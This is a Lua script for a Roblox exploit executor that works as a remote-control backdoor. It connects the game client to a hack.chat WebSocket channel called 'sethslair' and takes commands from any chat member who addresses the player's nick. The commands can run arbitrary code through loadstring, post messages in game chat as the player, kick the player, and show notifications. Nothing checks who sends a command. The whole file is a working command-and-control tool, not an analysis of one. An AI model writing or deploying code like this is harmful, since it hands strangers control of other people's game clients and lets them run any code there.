local Players = game:GetService("Players")
local HttpService = game:GetService("HttpService")
local TextChatService = game:GetService("TextChatService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local StarterGui = game:GetService("StarterGui")

local env = (type(getgenv) == "function" and getgenv()) or _G
local stateKey = "__hackchat_sethslair_listener"

local prev = env[stateKey]
if type(prev) == "table" then
    prev.active = false

    for _, conn in ipairs(prev.connections or {}) do
        if type(conn) == "table" and type(conn.Disconnect) == "function" then
            pcall(function()
                conn:Disconnect()
            end)
        elseif type(conn) == "function" then
            pcall(conn)
        end
    end

    if prev.ws and type(prev.ws.Close) == "function" then
        pcall(function()
            prev.ws:Close()
        end)
    end

    env[stateKey] = nil
end

local localPlayer = Players.LocalPlayer or Players.PlayerAdded:Wait()
local username = localPlayer.Name
local channel = "sethslair"
local wsUrl = "wss://hack.chat/chat-ws"

local connectWs = (type(WebSocket) == "table" and WebSocket.connect)
    or syn and syn.websocket and syn.websocket.connect
    or websocket and websocket.connect

if type(connectWs) ~= "function" then
    return
end

local okWs, ws = pcall(connectWs, wsUrl)
if not okWs or not ws then
    return
end

local session = {
    active = true,
    ws = ws,
    connections = {},
    members = { [username] = true }
}
env[stateKey] = session

local function trackConnection(signal, callback)
    if not signal or type(signal.Connect) ~= "function" then
        return
    end
    local okConn, conn = pcall(function()
        return signal:Connect(function(...)
            if session.active then
                callback(...)
            end
        end)
    end)
    if okConn and conn then
        table.insert(session.connections, conn)
    end
    return conn
end

local function sendHackChat(text)
    if not session.active or not ws or type(ws.Send) ~= "function" then
        return
    end
    pcall(function()
        ws:Send(HttpService:JSONEncode({
            cmd = "chat",
            text = text
        }))
    end)
end

local function sendHelp()
    sendHackChat([[commands:
- help : show this command list
- exec <text> : print <text> to console
- say <text> : send chat message in game
- kick [reason] : kick local player with optional reason
- notify <title> [| text] [| duration] : show notification (default 5s)]])
end

local function sendRobloxChat(msg)
    local textChannels = TextChatService:FindFirstChild("TextChannels")
    local generalChannel = textChannels and textChannels:FindFirstChild("RBXGeneral")
    if generalChannel and generalChannel:IsA("TextChannel") then
        pcall(function()
            generalChannel:SendAsync(msg)
        end)
        return
    end

    local chatEvents = ReplicatedStorage:FindFirstChild("DefaultChatSystemChatEvents")
    local sayRequest = chatEvents and chatEvents:FindFirstChild("SayMessageRequest")
    if sayRequest and sayRequest:IsA("RemoteEvent") then
        pcall(function()
            sayRequest:FireServer(msg, "All")
        end)
    end
end

local function parseNotifyArgs(raw)
    local trimmed = raw:match("^%s*(.-)%s*$")
    if trimmed == "" then
        return "Notification", "", 5
    end

    if trimmed:find("|", 1, true) then
        local parts = {}
        for part in (trimmed .. "|"):gmatch("([^|]*)|") do
            table.insert(parts, part:match("^%s*(.-)%s*$"))
        end
        local title = (parts[1] and parts[1] ~= "") and parts[1] or "Notification"
        local text = parts[2] or ""
        local duration = tonumber(parts[3]) or 5
        return title, text, duration
    end

    local tokens = {}
    local rest = trimmed
    while rest ~= "" do
        rest = rest:match("^%s*(.*)$")
        if rest == "" then
            break
        end
        local quoteChar = rest:sub(1, 1)
        if quoteChar == '"' or quoteChar == "'" then
            local captured, after = rest:match('^' .. quoteChar .. '(.-)' .. quoteChar .. '(.*)$')
            if captured then
                table.insert(tokens, captured)
                rest = after
            else
                table.insert(tokens, rest:sub(2))
                break
            end
        else
            local word, after = rest:match("^(%S+)(.*)$")
            if word then
                table.insert(tokens, word)
                rest = after
            else
                break
            end
        end
    end

    local title = (tokens[1] and tokens[1] ~= "") and tokens[1] or "Notification"
    local text = ""
    local duration = 5

    if #tokens == 2 then
        local num = tonumber(tokens[2])
        if num then
            duration = num
        else
            text = tokens[2]
        end
    elseif #tokens >= 3 then
        local num = tonumber(tokens[#tokens])
        if num then
            duration = num
            text = table.concat(tokens, " ", 2, #tokens - 1)
        else
            text = table.concat(tokens, " ", 2)
        end
    end

    return title, text, duration
end

local function sendNotification(rawArgs)
    local title, text, duration = parseNotifyArgs(rawArgs)
    local payload = {
        Title = title,
        Text = text,
        Duration = duration
    }

    pcall(function()
        StarterGui:SetCore("SendNotification", payload)
    end)
end

local function handleCommand(commandBody)
    local cmd, arg = commandBody:match("^%s*(%S+)%s*(.*)$")
    if not cmd then
        sendHelp()
        return
    end

    local lowerCmd = cmd:lower()

    if lowerCmd == "help" then
        sendHelp()
    elseif lowerCmd == "exec" then
        loadstring(arg)()
    elseif lowerCmd == "say" and arg ~= "" then
        sendRobloxChat(arg)
    elseif lowerCmd == "kick" then
        pcall(function()
            if arg ~= "" then
                localPlayer:Kick(arg)
            else
                localPlayer:Kick()
            end
        end)
    elseif lowerCmd == "notify" then
        sendNotification(arg)
    else
        sendHelp()
    end
end

local function resolveClosestMember(prefix)
    local lowerPrefix = prefix:lower()
    if lowerPrefix == "" then
        return nil
    end

    local candidates = {}
    for nick in pairs(session.members) do
        local lowerNick = nick:lower()
        if lowerNick:sub(1, #lowerPrefix) == lowerPrefix then
            table.insert(candidates, nick)
        end
    end

    if #candidates == 0 then
        return nil
    end

    table.sort(candidates, function(a, b)
        local la, lb = a:lower(), b:lower()
        if la == lb then
            return a < b
        end
        return la < lb
    end)

    return candidates[1]
end

pcall(function()
    ws:Send(HttpService:JSONEncode({
        cmd = "join",
        channel = channel,
        nick = username
    }))
end)

trackConnection(ws.OnMessage, function(rawMessage)
    local ok, payload = pcall(function()
        return HttpService:JSONDecode(rawMessage)
    end)

    if not ok or type(payload) ~= "table" then
        return
    end

    local cmd = payload.cmd

    if cmd == "onlineSet" and type(payload.nicks) == "table" then
        session.members = { [username] = true }
        for _, nick in ipairs(payload.nicks) do
            if type(nick) == "string" then
                session.members[nick] = true
            end
        end
    elseif cmd == "onlineAdd" and type(payload.nick) == "string" then
        session.members[payload.nick] = true
    elseif cmd == "onlineRemove" and type(payload.nick) == "string" then
        session.members[payload.nick] = nil
    elseif cmd == "chat" and type(payload.text) == "string" then
        local prefix, messageBody = payload.text:match("^%s*,([^%s]+)%s+(.+)$")
        if prefix and messageBody then
            local targetNick = resolveClosestMember(prefix)
            if targetNick == username then
                handleCommand(messageBody)
            end
        end
    end
end)

trackConnection(ws.OnClose, function()
    session.active = false
    if env[stateKey] == session then
        env[stateKey] = nil
    end
end)
